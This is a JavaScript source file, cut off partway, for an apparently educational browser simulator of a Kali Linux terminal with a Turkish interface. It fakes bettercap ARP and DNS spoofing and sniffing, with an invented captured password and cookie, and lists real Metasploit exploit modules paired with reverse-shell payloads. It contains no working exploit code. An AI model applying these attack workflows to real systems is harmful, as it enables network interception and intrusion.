/**
 * LFL // KALI LIVE ENGINE (v5.2)
 * - Real-time, time-linked dynamic CLI outputs
 * - Argument / Flag-aware parser (ffuf -u/-mc, nmap -p/target, curl, dig, ping, hping3)
 * - Stateful Virtual Filesystem (cd, pwd, ls, mkdir, touch, cat, echo >, rm, grep, head, tail, wc)
 * - Unix Pipe (|) support (e.g. cat auth.log | grep Failed)
 * - Interactive Sub-Shell Modes (bettercap, msfconsole, mysql, python3, redis-cli)
 */
(function (global) {
    'use strict';

    const CORE_BUILTINS = new Set([
        'help', '?', 'clear', 'whoami', 'id', 'pwd', 'cd', 'ls', 'dir', 'mkdir', 'touch',
        'cat', 'head', 'tail', 'grep', 'echo', 'rm', 'uname', 'df', 'free', 'ps', 'ip', 'route', 'arp',
        'apt', 'apt-get', 'dpkg', 'which', 'color', 'spinworld', 'ai', 'updates', 'changelog', 'matrix', 'radio', 'music',
        'exit', 'quit', 'q', 'set', 'watch', '#', 'rooms', 'odalar', 'room', 'oda', 'sozluk', 'man', 'whatis'
    ]);

    const TOP10_TOOLS = ['nmap', 'ffuf', 'gobuster', 'bettercap', 'sqlmap', 'hydra', 'hping3', 'tshark', 'tcpdump', 'nikto', 'responder', 'msfconsole', 'msfvenom', 'john', 'hashcat', 'nc'];

    function loadInstalled() {
        try { return JSON.parse(sessionStorage.getItem('lfl_expert_session_pkgs') || '[]'); } catch (e) { return []; }
    }
    function saveInstalled(arr) {
        try { sessionStorage.setItem('lfl_expert_session_pkgs', JSON.stringify(arr)); } catch (e) {}
    }

    const state = {
        mode: null, // null | 'bettercap' | 'msf' | 'mysql' | 'python' | 'redis'
        termMode: (typeof localStorage !== 'undefined' && localStorage.getItem('lfl_term_mode')) || 'basic',
        aptUpdated: false,
        pendingAptPkgs: null,
        installedPkgs: loadInstalled(),
        activeStreamTimer: null,
        activeStreamEl: null,
        activeStreamKind: null,
        activeStreamCount: 0,
        activeStreamOnStop: null,
        lastCmd: '',
        lastOutPlain: '',
        msfModule: null,
        msfFullModule: null,
        msfPayload: null,
        msfRhost: '10.10.1.5',
        msfRport: '1099',
        msfLhost: '192.168.1.105',
        msfLport: '4444',
        msfSessionOpen: false,
        bettercapProbe: false,
        bettercapSpoof: false,
        bettercapSniff: false,
        cwd: '/home/kali'
    };

    const vfs = {
        '/home/kali': {
            type: 'dir',
            entries: {
                'targets.txt': { type: 'file', content: '10.10.1.5\n192.168.1.1\napi.internal.corp\n10.10.1.42' },
                'notes.txt': { type: 'file', content: '# LFL Operasyon Notlari\n- Port 22 & 443 acik\n- /backup.zip kontrol edilecek\n- Flag formati: LFL{...}' },
                'auth.log': {
                    type: 'file',
                    content: 'Nov 30 23:12:04 kali sshd[1420]: Accepted publickey for burak_wyxz from 192.168.1.105\n'
                           + 'Nov 30 23:14:19 kali sshd[1488]: Failed password for invalid user admin from 185.220.101.44 port 51204 ssh2\n'
                           + 'Nov 30 23:14:22 kali sshd[1489]: Failed password for root from 185.220.101.44 port 51210 ssh2\n'
                           + 'Nov 30 23:15:01 kali sudo[1512]: burak_wyxz : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/bettercap'
                },
                'exploits': {
                    type: 'dir',
                    entries: {
                        'scanner.py': { type: 'file', content: '#!/usr/bin/env python3\nimport socket\nprint("[+] LFL Port Scanner Ready")' }
                    }
                }
            }
        },
        '/etc': {
            type: 'dir',
            entries: {
                'hosts': { type: 'file', content: '127.0.0.1\tlocalhost\n10.10.1.5\tmetasploitable.localdomain api.internal.corp\n192.168.1.1\tgateway.local' },
                'os-release': { type: 'file', content: 'PRETTY_NAME="Kali GNU/Linux Rolling"\nNAME="Kali GNU/Linux"\nVERSION_ID="2026.1"\nID=kali\nID_LIKE=debian\nHOME_URL="https://www.kali.org/"' },
                'passwd': { type: 'file', content: 'root:x:0:0:root:/root:/bin/bash\nkali:x:1000:1000:Sunny,,,:/home/kali:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin' }
            }
        }
    };

    function pad2(n) { return String(n).padStart(2, '0'); }
    function nowTime() {
        const d = new Date();
        return `${pad2(d.getHours())}:${pad2(d.getMinutes())}:${pad2(d.getSeconds())}`;
    }
    function nowFull() {
        const d = new Date();
        return `${d.getFullYear()}-${pad2(d.getMonth() + 1)}-${pad2(d.getDate())} ${nowTime()}`;
    }
    function rand(min, max) { return Math.floor(Math.random() * (max - min + 1)) + min; }
    function pick(arr) { return arr[Math.floor(Math.random() * arr.length)]; }
    function randMac() {
        const hex = '0123456789abcdef';
        let m = [];
        for (let i = 0; i < 6; i++) m.push(hex[rand(0, 15)] + hex[rand(0, 15)]);
        return m.join(':');
    }
    function esc(s) {
        return String(s || '')
            .replace(/&/g, '&amp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;');
    }
    function stripHtml(html) {
        return String(html || '').replace(/<[^>]*>/g, '');
    }

    function resolvePath(p) {
        if (!p || p === '~') return '/home/kali';
        if (p.startsWith('~/')) p = '/home/kali/' + p.slice(2);
        const base = p.startsWith('/') ? [] : state.cwd.split('/').filter(Boolean);
        const parts = p.split('/').filter(Boolean);
        for (const seg of parts) {
            if (seg === '.') continue;
            if (seg === '..') base.pop();
            else base.push(seg);
        }
        return '/' + base.join('/');
    }

    function getNode(absPath) {
        if (absPath === '/') return { type: 'dir', entries: { home: { type: 'dir', entries: { kali: vfs['/home/kali'] } }, etc: vfs['/etc'] } };
        if (vfs[absPath]) return vfs[absPath];
        if (absPath.startsWith('/home/kali/')) {
            const rel = absPath.slice('/home/kali/'.length).split('/').filter(Boolean);
            let cur = vfs['/home/kali'];
            for (const seg of rel) {
                if (!cur || cur.type !== 'dir' || !cur.entries[seg]) return null;
                cur = cur.entries[seg];
            }
            return cur;
        }
        if (absPath.startsWith('/etc/')) {
            const rel = absPath.slice('/etc/'.length).split('/').filter(Boolean);
            let cur = vfs['/etc'];
            for (const seg of rel) {
                if (!cur || cur.type !== 'dir' || !cur.entries[seg]) return null;
                cur = cur.entries[seg];
            }
            return cur;
        }
        return null;
    }

    function getParentAndName(absPath) {
        const parts = absPath.split('/').filter(Boolean);
        const name = parts.pop();
        const parentPath = '/' + parts.join('/');
        return { parent: getNode(parentPath), name };
    }

    function getFlag(tokens, ...flags) {
        for (let i = 0; i < tokens.length; i++) {
            if (flags.includes(tokens[i]) && tokens[i + 1] && !tokens[i + 1].startsWith('-')) {
                return tokens[i + 1];
            }
        }
        return null;
    }

    function updatePromptUI() {
        const line1 = document.querySelector('.kali-input-line-block .kali-prompt-line1');
        const line2 = document.querySelector('.kali-input-line-block .kali-prompt-line2');
        const pathEl = document.querySelector('.kali-input-line-block .kali-path');
        const input = document.getElementById('kali-terminal-input');
        if (!line1 || !line2) return;

        if (pathEl) {
            pathEl.textContent = state.cwd === '/home/kali' ? '~' : state.cwd.replace('/home/kali', '~');
        }

        if (state.pendingAptPkgs) {
            line1.style.display = 'none';
            line2.innerHTML = `<span style="color:#fbbf24;font-weight:800;">Do you want to continue? [Y/n]</span>`;
            if (input) input.placeholder = "Y (Enter) veya n yazın...";
        } else if (!state.mode) {
            line1.style.display = '';
            line2.innerHTML = '└─$';
            if (input) input.placeholder = "Komut yazın (örn: sudo bettercap, ffuf -u http://hedef.com/FUZZ -mc 200, cat auth.log | grep Failed)...";
        } else if (state.mode === 'bettercap') {
            line1.style.display = 'none';
            line2.innerHTML = `<span style="color:#f43f5e;font-weight:800;">192.168.1.0/24</span> <span style="color:#38bdf8;font-weight:800;">»</span>`;
            if (input) input.placeholder = "bettercap komutu (net.probe on, net.show, net.sniff on, wifi.recon on, exit)...";
        } else if (state.mode === 'msf') {
            line1.style.display = 'none';
            const modName = state.msfFullModule ? state.msfFullModule.replace(/^exploit\//, '') : state.msfModule;
            const mod = modName ? ` <span style="color:#ef4444;">exploit(${esc(modName)})</span>` : '';
            line2.innerHTML = `<span style="color:#f87171;font-weight:800;text-decoration:underline;">msf6</span>${mod} <span style="color:#e2e8f0;">&gt;</span>`;
            if (input) input.placeholder = "msf6 komutu (use, set PAYLOAD, set RHOSTS, set LHOST, show options, exploit, exit)...";
        } else if (state.mode === 'meterpreter') {
            line1.style.display = 'none';
            line2.innerHTML = `<span style="color:#34d399;font-weight:800;text-decoration:underline;">meterpreter</span> <span style="color:#e2e8f0;">&gt;</span>`;
            if (input) input.placeholder = "meterpreter komutu (sysinfo, getuid, ps, ifconfig, shell, background, exit)...";
        } else if (state.mode === 'msf_shell') {
            line1.style.display = 'none';
            line2.innerHTML = `<span style="color:#fde047;font-weight:800;">root@metasploitable:/#</span>`;
            if (input) input.placeholder = "Uzak Linux kabuğu (whoami, id, uname -a, hostname, ls, exit)...";
        } else if (state.mode === 'mysql') {
            line1.style.display = 'none';
            line2.innerHTML = `<span style="color:#38bdf8;font-weight:800;">mysql&gt;</span>`;
            if (input) input.placeholder = "SQL komutu (SHOW TABLES;, SELECT * FROM operators;, exit)...";
        } else if (state.mode === 'python') {
            line1.style.display = 'none';
            line2.innerHTML = `<span style="color:#fbbf24;font-weight:800;">&gt;&gt;&gt;</span>`;
            if (input) input.placeholder = "Python3 ifadesi (print(2+2), exit())...";

        } else if (state.mode === 'redis') {
            line1.style.display = 'none';
            line2.innerHTML = `<span style="color:#f87171;font-weight:800;">127.0.0.1:6379&gt;</span>`;
            if (input) input.placeholder = "Redis komutu (PING, KEYS *, INFO, exit)...";
        }
    }

    function getEchoPromptHtml(trimmed) {
        if (state.pendingAptPkgs) {
            return `<div class="kali-input-row"><span class="kali-prompt-line2"><span style="color:#fbbf24;font-weight:800;">Do you want to continue? [Y/n]</span></span><span class="kali-executed-text">${esc(trimmed)}</span></div>`;
        }
        if (!state.mode) {
            const dispPath = state.cwd === '/home/kali' ? '~' : state.cwd.replace('/home/kali', '~');
            return `
                <div class="kali-prompt-line1">┌──(<span class="kali-user">Sunny</span><span class="kali-skull">㉿</span><span class="kali-host">SUNNY</span>)-[<span class="kali-path">${esc(dispPath)}</span>]</div>
                <div class="kali-input-row"><span class="kali-prompt-line2">└─$</span><span class="kali-executed-text">${esc(trimmed)}</span></div>
            `;
        }
        let p = '└─$';
        if (state.mode === 'bettercap') p = `<span style="color:#f43f5e;font-weight:800;">192.168.1.0/24 »</span>`;
        else if (state.mode === 'msf') {
            const modName = state.msfFullModule ? state.msfFullModule.replace(/^exploit\//, '') : state.msfModule;
            p = `<span style="color:#f87171;font-weight:800;">msf6 ${modName ? 'exploit(' + esc(modName) + ') ' : ''}&gt;</span>`;
        }
        else if (state.mode === 'meterpreter') p = `<span style="color:#34d399;font-weight:800;">meterpreter &gt;</span>`;
        else if (state.mode === 'msf_shell') p = `<span style="color:#fde047;font-weight:800;">root@metasploitable:/#</span>`;
        else if (state.mode === 'mysql') p = `<span style="color:#38bdf8;font-weight:800;">mysql&gt;</span>`;
        else if (state.mode === 'python') p = `<span style="color:#fbbf24;font-weight:800;">&gt;&gt;&gt;</span>`;
        else if (state.pendingAptPkgs) p = `<span style="color:#fbbf24;font-weight:800;">Do you want to continue? [Y/n]</span>`;
        else if (state.mode === 'redis') p = `<span style="color:#f87171;font-weight:800;">127.0.0.1:6379&gt;</span>`;

        return `<div class="kali-input-row"><span class="kali-prompt-line2">${p}</span><span class="kali-executed-text">${esc(trimmed)}</span></div>`;
    }

    function handleVfsCommand(rawCmd) {
        const trimmed = rawCmd.trim();
        const redirMatch = trimmed.match(/^echo\s+(['"]?)(.*?)\1\s*(>>?)\s*(\S+)$/i);
        if (redirMatch) {
            const text = redirMatch[2];
            const op = redirMatch[3];
            const targetPath = resolvePath(redirMatch[4]);
            const { parent, name } = getParentAndName(targetPath);
            if (!parent || parent.type !== 'dir') return `<span style="color:#f87171;">bash: ${esc(redirMatch[4])}: Böyle bir dosya ya da dizin yok</span>`;
            if (op === '>>' && parent.entries[name] && parent.entries[name].type === 'file') {
                parent.entries[name].content += '\n' + text;
            } else {
                parent.entries[name] = { type: 'file', content: text };
            }
            return `<span style="color:#64748b;">[${nowTime()}] ${esc(name)} güncellendi (${text.length} byte)</span>`;
        }

        const tokens = trimmed.split(/\s+/);
        const bin = (tokens[0] || '').toLowerCase();

        if (bin === 'pwd') return `<span style="color:#e2e8f0;">${esc(state.cwd)}</span>`;
        if (bin === 'cd') {
            const target = resolvePath(tokens[1] || '~');
            const node = getNode(target);
            if (!node || node.type !== 'dir') return `<span style="color:#f87171;">bash: cd: ${esc(tokens[1] || '')}: Böyle bir dizin yok</span>`;
            state.cwd = target;
            updatePromptUI();
            return '';
        }
        if (bin === 'ls' || bin === 'dir') {
            const showAll = tokens.some(t => t.includes('a'));
            const showLong = tokens.some(t => t.includes('l'));
            const targetArg = tokens.slice(1).find(t => !t.startsWith('-'));
            const target = resolvePath(targetArg || state.cwd);
            const node = getNode(target);
            if (!node) return `<span style="color:#f87171;">ls: '${esc(targetArg)}': Böyle bir dosya ya da dizin yok</span>`;
            if (node.type === 'file') return `<span style="color:#e2e8f0;">${esc(targetArg)}</span>`;
            const keys = Object.keys(node.entries);
            if (!showLong) {
                const items = (showAll ? ['.', '..'] : []).concat(keys).map(k => {
                    const isDir = k === '.' || k === '..' || (node.entries[k] && node.entries[k].type === 'dir');
                    return isDir ? `<span style="color:#38bdf8;font-weight:700;">${esc(k)}/</span>` : `<span style="color:#e2e8f0;">${esc(k)}</span>`;
                });
                return items.join('  ');
            }
            let out = `total ${keys.length * 4}\n`;
            if (showAll) {
                out += `drwxr-xr-x 4 kali kali 4096 ${nowFull()} <span style="color:#38bdf8;">.</span>\n`;
                out += `drwxr-xr-x 3 root root 4096 ${nowFull()} <span style="color:#38bdf8;">..</span>\n`;
            }
            keys.forEach(k => {
                const e = node.entries[k];
                if (e.type === 'dir') {
                    out += `drwxr-xr-x 2 kali kali 4096 ${nowFull()} <span style="color:#38bdf8;font-weight:700;">${esc(k)}/</span>\n`;
                } else {
                    const sz = String((e.content || '').length).padStart(4, ' ');
                    out += `-rw-r--r-- 1 kali kali ${sz} ${nowFull()} ${esc(k)}\n`;
                }
            });
            return `<pre style="color:#e2e8f0;font-size:12px;margin:0;">${out.trimEnd()}</pre>`;
        }
        if (bin === 'mkdir') {
            if (!tokens[1]) return `<span style="color:#f87171;">mkdir: eksik işlenen</span>`;
            const target = resolvePath(tokens[1]);
            const { parent, name } = getParentAndName(target);
            if (!parent || parent.type !== 'dir') return `<span style="color:#f87171;">mkdir: '${esc(tokens[1])}' oluşturulamadı</span>`;
            parent.entries[name] = { type: 'dir', entries: {} };
            return `<span style="color:#34d399;">[+] Dizin oluşturuldu: ${esc(target)}</span>`;
        }
        if (bin === 'touch') {
            if (!tokens[1]) return `<span style="color:#f87171;">touch: dosya adı belirtin</span>`;
            const target = resolvePath(tokens[1]);
            const { parent, name } = getParentAndName(target);
            if (!parent || parent.type !== 'dir') return `<span style="color:#f87171;">touch: '${esc(tokens[1])}' oluşturulamadı</span>`;
            if (!parent.entries[name]) parent.entries[name] = { type: 'file', content: '' };
            return '';
        }
        if (bin === 'rm') {
            const targetArg = tokens.slice(1).find(t => !t.startsWith('-'));
            if (!targetArg) return `<span style="color:#f87171;">rm: eksik dosya adı</span>`;
            const target = resolvePath(targetArg);
            const { parent, name } = getParentAndName(target);
            if (!parent || !parent.entries[name]) return `<span style="color:#f87171;">rm: '${esc(targetArg)}' silinemedi: Böyle bir dosya yok</span>`;
            delete parent.entries[name];
            return '';
        }
        if (bin === 'cat' || bin === 'head' || bin === 'tail') {
            const targetArg = tokens.slice(1).find(t => !t.startsWith('-'));
            if (!targetArg) return `<span style="color:#f87171;">${bin}: dosya adı belirtin</span>`;
            const node = getNode(resolvePath(targetArg));
            if (!node) return `<span style="color:#f87171;">${bin}: ${esc(targetArg)}: Böyle bir dosya ya da dizin yok</span>`;
            if (node.type === 'dir') return `<span style="color:#f87171;">${bin}: ${esc(targetArg)}: Bir dizin</span>`;
            const lines = (node.content || '').split('\n');
            const sliced = bin === 'head' ? lines.slice(0, 5) : (bin === 'tail' ? lines.slice(-5) : lines);
            return `<pre style="color:#a7f3d0;font-size:12px;margin:0;white-space:pre-wrap;">${esc(sliced.join('\n'))}</pre>`;
        }
        if (bin === 'grep' && tokens.length >= 3) {
            const pattern = tokens[1].replace(/^['"]|['"]$/g, '');
            const node = getNode(resolvePath(tokens[2]));
            if (!node || node.type !== 'file') return `<span style="color:#f87171;">grep: ${esc(tokens[2])}: Dosya bulunamadı</span>`;
            const hits = (node.content || '').split('\n').filter(l => l.toLowerCase().includes(pattern.toLowerCase()));
            return hits.length
                ? `<pre style="color:#fde047;font-size:12px;margin:0;">${esc(hits.join('\n'))}</pre>`
                : `<span style="color:#64748b;">(Eşleşme bulunamadı)</span>`;
        }
        return null;
    }

    function applyPipeFilter(rawOutputHtml, pipeStage) {
        const plain = stripHtml(rawOutputHtml);
        const lines = plain.split('\n');
        const tokens = pipeStage.trim().split(/\s+/);
        const pBin = (tokens[0] || '').toLowerCase();

        if (pBin === 'grep') {
            const q = (tokens.slice(1).find(t => !t.startsWith('-')) || '').replace(/^['"]|['"]$/g, '').toLowerCase();
            const inv = tokens.includes('-v');
            const filtered = lines.filter(l => inv ? !l.toLowerCase().includes(q) : l.toLowerCase().includes(q));
            return filtered.length
                ? `<pre style="color:#fde047;font-size:12px;margin:0;white-space:pre-wrap;">${esc(filtered.join('\n'))}</pre>`
                : `<span style="color:#64748b;">(grep '${esc(q)}' için eşleşme yok)</span>`;
        }
        if (pBin === 'wc') return `<span style="color:#38bdf8;">${lines.filter(Boolean).length} satır</span>`;
        if (pBin === 'head') return `<pre style="color:#a7f3d0;font-size:12px;margin:0;">${esc(lines.slice(0, 5).join('\n'))}</pre>`;
        if (pBin === 'tail') return `<pre style="color:#a7f3d0;font-size:12px;margin:0;">${esc(lines.slice(-5).join('\n'))}</pre>`;
        if (pBin === 'sort') return `<pre style="color:#a7f3d0;font-size:12px;margin:0;">${esc([...lines].sort().join('\n'))}</pre>`;
        return rawOutputHtml;
    }

    function handleActiveSubshell(rawCmd) {
        if (!state.mode) return null;
        const cmd = rawCmd.trim();
        const lower = cmd.toLowerCase();

        if (lower === 'exit' || lower === 'quit' || lower === 'q' || lower === 'exit()') {
            if (state.mode === 'msf_shell') {
                state.mode = 'meterpreter';
                updatePromptUI();
                return `<span style="color:#94a3b8;">[*] Uzak kabuk kapatıldı, Meterpreter oturumuna dönüldü.</span>`;
            }
            if (state.mode === 'meterpreter') {
                state.mode = 'msf';
                state.msfSessionOpen = false;
                updatePromptUI();
                return `<span style="color:#fbbf24;">[*] Shutting down session: 1\n[*] ${esc(state.msfRhost)} - Meterpreter session 1 closed.  Reason: User exit</span>`;
            }
            state.mode = null;
            state.msfModule = null;
            state.msfFullModule = null;
            updatePromptUI();
            return `<span style="color:#94a3b8;"></span>`;
        }

        if (state.mode === 'bettercap') {
            if (lower === 'help' || lower === '?') {
                return `<pre style="color:#e2e8f0;font-family:var(--font-mono);font-size:12px;">
<span style="color:#38bdf8;font-weight:800;">bettercap v2.32.0 Interaktif Modüller (${nowTime()}):</span>
  <span style="color:#34d399;">net.probe on</span>       Ağdaki aktif cihazları keşfetmeye başlar
  <span style="color:#34d399;">net.show</span>           Keşfedilen LAN cihazlarını (IP/MAC/Vendor) listeler
  <span style="color:#34d399;">arp.spoof on</span>       MITM ARP zehirlemesini simüle eder
  <span style="color:#34d399;">net.sniff on</span>       Ağ trafiğindeki canlı paketleri yakalar
  <span style="color:#34d399;">wifi.recon on</span>      Yakındaki Wi-Fi AP ve istemcileri tarar
  <span style="color:#34d399;">wifi.show</span>          Bulunan Wi-Fi ağlarını tablo olarak döker
  <span style="color:#f87171;">exit / quit</span>        bettercap'ten çıkıp Kali kabuğuna döner</pre>`;
            }
            if (lower.startsWith('net.probe')) {
                state.bettercapProbe = !lower.includes('off');
                return `<pre style="color:#a7f3d0;font-size:12px;">[${nowTime()}] [sys.log] [inf] net.probe ${state.bettercapProbe ? 'started' : 'stopped'} on eth0 (192.168.1.0/24)
[${nowTime()}] [endpoint.new] endpoint <span style="color:#38bdf8;">192.168.1.${rand(10,45)}</span> detected as ${randMac()} (Apple, Inc.)
[${nowTime()}] [endpoint.new] endpoint <span style="color:#38bdf8;">192.168.1.${rand(50,99)}</span> detected as ${randMac()} (Xiaomi Communications)</pre>`;
            }
            if (lower === 'net.show') {
                return `<pre style="color:#e2e8f0;font-size:11.5px;">
┌───────────────┬───────────────────┬─────────────┬──────────────────────────┬──────────┐
│ IP            │ MAC               │ Name        │ Vendor                   │ Sent/Rec │
├───────────────┼───────────────────┼─────────────┼──────────────────────────┼──────────┤
│ 192.168.1.1   │ ${randMac()} │ gateway     │ Cisco Systems, Inc       │ ${rand(120,900)} / ${rand(80,600)} │
│ 192.168.1.105 │ 08:00:27:fa:41:99 │ Sunny-Kali  │ Oracle VirtualBox NIC    │ ${rand(40,200)} / ${rand(40,200)} │
│ 192.168.1.${rand(12,35)}  │ ${randMac()} │ iPhone-Pro  │ Apple, Inc.              │ ${rand(10,90)} / ${rand(10,80)}  │
│ 192.168.1.${rand(40,85)}  │ ${randMac()} │ Win11-Corp  │ Intel Corporate          │ ${rand(200,950)} / ${rand(150,700)} │
└───────────────┴───────────────────┴─────────────┴──────────────────────────┴──────────┘
<span style="color:#64748b;">Son Tarama: ${nowFull()} | İpucu: 'net.sniff on' veya 'arp.spoof on' deneyin.</span></pre>`;
            }
            if (lower.startsWith('arp.spoof')) {
                state.bettercapSpoof = !lower.includes('off');
                return `<pre style="color:#fbbf24;font-size:12px;">[${nowTime()}] [sys.log] [inf] arp.spoof ${state.bettercapSpoof ? 'started (fullduplex=true)' : 'stopped'}
[${nowTime()}] [arp.spoof] spoofing 192.168.1.0/24 -> gateway 192.168.1.1 (${rand(18,44)} pkt/s)</pre>`;
            }
            if (lower.startsWith('net.sniff')) {
                state.bettercapSniff = !lower.includes('off');
                const vicIp = '192.168.1.' + rand(15, 79);
                return `<pre style="color:#7dd3fc;font-size:11.5px;line-height:1.45;">[${nowTime()}] [sys.log] [inf] net.sniff ${state.bettercapSniff ? 'started on eth0 (MITM Promiscuous)' : 'stopped'}
[${nowTime()}] [net.sniff.dns] ${vicIp} -&gt; 192.168.1.1 : A? portal.lfl-corp.local (${rand(1,4)}ms)
[${nowTime()}] [net.sniff.http] <span style="color:#fbbf24;">POST http://portal.lfl-corp.local/auth/login</span>
    ├─ Host: portal.lfl-corp.local | User-Agent: Mozilla/5.0 (Windows NT 10.0)
    └─ <span style="color:#34d399;font-weight:800;">[CREDENTIAL CAPTURED] username=m.demir&amp;password=Winter2026!&amp;remember=1</span>
[${nowTime()}] [net.sniff.cookie] <span style="color:#f43f5e;">Cookie: PHPSESSID=eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYWRtaW4ifQ.${rand(10000,99999)}</span>
[${nowTime()}] [net.sniff.tls] ${vicIp}:51422 &lt;-&gt; 104.21.${rand(10,99)}.${rand(10,200)}:443 [TLS 1.3 ClientHello SNI=sso.internal.corp]</pre>`;
            }
            if (lower.startsWith('dns.spoof') || lower.startsWith('http.proxy')) {
                return `<pre style="color:#c084fc;font-size:11.5px;">[${nowTime()}] [sys.log] [inf] ${esc(cmd.split(' ')[0])} active (all -&gt; 192.168.1.105)
[${nowTime()}] [dns.spoof] Spoofing DNS A record for <span style="color:#fde047;">*.lfl-corp.local</span> -&gt; 192.168.1.105 (Attacker Proxy)</pre>`;
            }
            if (lower.startsWith('wifi.recon') || lower === 'wifi.show') {
                return `<pre style="color:#c084fc;font-size:11.5px;">[${nowTime()}] [wifi.recon] Channel hopping active (CH 1, 6, 11, 36)
┌───────────────────┬──────────────────────┬──────────┬────┬──────┬─────────┐
│ BSSID             │ ESSID                │ Enc      │ CH │ RSSI │ Clients │
├───────────────────┼──────────────────────┼──────────┼────┼──────┼─────────┤
│ ${randMac()} │ LFL_CORP_5G          │ WPA2-PSK │ 36 │ -${rand(42,58)}dB │ ${rand(2,8)}       │
│ ${randMac()} │ CyberCafe_Guest      │ WPA2     │  6 │ -${rand(61,75)}dB │ ${rand(1,4)}       │
│ ${randMac()} │ &lt;hidden&gt;             │ WPA3-SAE │ 11 │ -${rand(68,84)}dB │ 1       │
└───────────────────┴──────────────────────┴──────────┴────┴──────┴─────────┘</pre>`;
            }
            return `<span style="color:#f87171;">[!] bettercap: '${esc(cmd)}' modülü bulunamadı. 'help' veya 'exit' yazın.</span>`;
        }

        if (state.mode === 'msf') {
            if (lower === 'help' || lower === '?') {
                return `<pre style="color:#e2e8f0;font-size:12px;">
<span style="color:#f87171;font-weight:800;">Metasploit Lab Simulator v6.4.12 (${nowTime()}):</span>
  show exploits            10 hazır zafiyet modülünü ve hedef portlarını listeler
  search &lt;kelime&gt;          Modül ara (ör: search java_rmi, search smb, search ftp)
  use &lt;modül|no&gt;           Modül seç (ör: use 0 veya use exploit/multi/misc/java_rmi_server)
  set PAYLOAD &lt;tip&gt;        Payload seç (reverse_tcp, bind_tcp, cmd/unix/...)
  set RHOSTS &lt;hedef_ip&gt;    Hedef laboratuvar IP adresi (ör: 10.10.1.5)
  set LHOST &lt;kendi_ip&gt;     Kendi Kali/WSL IP adresiniz (ör: 192.168.1.105)
  show options             Seçili modül ve payload ayarlarını gösterir
  show payloads            Uyumlu payload tiplerini listeler
  sessions -l / -i 1       Açık oturumları listeler veya bağlanır
  exploit / run            Eğitim laboratuvarı oturumunu başlatır
  exit                     msfconsole arayüzünden çıkar</pre>`;
            }
            const MSF_EXPLOITS = [
                { id: 0, mod: 'exploit/multi/misc/java_rmi_server', date: '2011-10-15', rank: 'excellent', port: '1099', pay: 'java/meterpreter/reverse_tcp', kind: 'meterpreter', desc: 'Java RMI Server Insecure Default Config (Port 1099)' },
                { id: 1, mod: 'exploit/windows/smb/ms17_010_eternalblue', date: '2017-03-14', rank: 'average', port: '445', pay: 'windows/x64/meterpreter/reverse_tcp', kind: 'meterpreter', desc: 'MS17-010 EternalBlue SMBv1 RCE (Port 445)' },
                { id: 2, mod: 'exploit/unix/ftp/vsftpd_234_backdoor', date: '2011-07-03', rank: 'excellent', port: '21', pay: 'cmd/unix/interact', kind: 'shell', desc: 'VSFTPD v2.3.4 Backdoor Command Shell (Port 21)' },
                { id: 3, mod: 'exploit/multi/samba/usermap_script', date: '2007-05-14', rank: 'excellent', port: '445', pay: 'cmd/unix/reverse_netcat', kind: 'shell', desc: 'Samba 3.0.20 Username Map Script Shell (Port 139/445)' },
                { id: 4, mod: 'exploit/unix/irc/unreal_ircd_3281_backdoor', date: '2010-06-12', rank: 'excellent', port: '6667', pay: 'cmd/unix/reverse_perl', kind: 'shell', desc: 'UnrealIRCd 3.2.8.1 Backdoor Execution (Port 6667)' },
                { id: 5, mod: 'exploit/multi/http/tomcat_mgr_upload', date: '2009-11-09', rank: 'excellent', port: '8180', pay: 'java/meterpreter/reverse_tcp', kind: 'meterpreter', desc: 'Apache Tomcat Manager WAR Deploy (Port 8080/8180)' },
                { id: 6, mod: 'exploit/unix/misc/distcc_exec', date: '2002-02-01', rank: 'excellent', port: '3632', pay: 'cmd/unix/reverse_bash', kind: 'shell', desc: 'DistCC Daemon Command Execution (Port 3632)' },
                { id: 7, mod: 'exploit/multi/http/apache_mod_cgi_bash_env_exec', date: '2014-09-24', rank: 'excellent', port: '80', pay: 'linux/x86/meterpreter/reverse_tcp', kind: 'meterpreter', desc: 'Apache mod_cgi Bash Environment (Shellshock Port 80)' },
                { id: 8, mod: 'exploit/linux/postgres/postgres_payload', date: '2007-06-05', rank: 'excellent', port: '5432', pay: 'linux/x86/meterpreter/reverse_tcp', kind: 'meterpreter', desc: 'PostgreSQL 8.3 UDF Payload Execution (Port 5432)' },
                { id: 9, mod: 'exploit/unix/ftp/proftpd_133c_backdoor', date: '2010-12-02', rank: 'excellent', port: '2121', pay: 'cmd/unix/reverse', kind: 'shell', desc: 'ProFTPD 1.3.3c Backdoor Command Execution (Port 2121)' }
            ];
            if (lower === 'show exploits' || lower === 'exploit options' || lower.startsWith('search')) {
                const q = lower.startsWith('search') ? (cmd.split(' ').slice(1).join(' ').toLowerCase() || '') : '';
                const list = q ? MSF_EXPLOITS.filter(e => e.mod.includes(q) || e.desc.toLowerCase().includes(q) || e.port === q) : MSF_EXPLOITS;
                const rows = (list.length ? list : MSF_EXPLOITS).map(e =>
                    `   ${String(e.id).padEnd(2, ' ')} ${e.mod.padEnd(46, ' ')} ${e.date}  ${e.rank.padEnd(9, ' ')} ${e.desc}`
                ).join('\n');
                return `<pre style="color:#7dd3fc;font-size:11.5px;">Exploit Modules${q ? ` matching '${esc(q)}'` : ' (10 Lab Modules)'} (${nowTime()}):
====================================================================================================
   #  Name                                           Disclosure  Rank       Description
   -  ----                                           ----------  ----       -----------
${rows}

<span style="color:#fde047;">[*] Seçmek için: 'use 0' .. 'use 9' veya 'use &lt;modül_adı&gt;' yazın.</span></pre>`;
            }
            if (lower.startsWith('use ')) {
                const rawMod = cmd.substring(4).trim();
                const byNum = /^\d+$/.test(rawMod) ? MSF_EXPLOITS.find(e => e.id === parseInt(rawMod, 10)) : null;
                const byName = MSF_EXPLOITS.find(e => e.mod.toLowerCase() === rawMod.toLowerCase() || e.mod.toLowerCase().includes(rawMod.toLowerCase()));
                const chosen = byNum || byName;
                if (chosen) {
                    state.msfFullModule = chosen.mod;
                    state.msfModule = chosen.mod.split('/').pop();
                    state.msfRport = chosen.port;
                    state.msfPayload = chosen.pay;
                } else {
                    state.msfFullModule = rawMod;
                    state.msfModule = rawMod.split('/').pop() || 'java_rmi_server';
                    state.msfRport = rawMod.includes('smb') ? '445' : (rawMod.includes('ftp') ? '21' : '1099');
                    if (!state.msfPayload) state.msfPayload = 'java/meterpreter/reverse_tcp';
                }
                updatePromptUI();
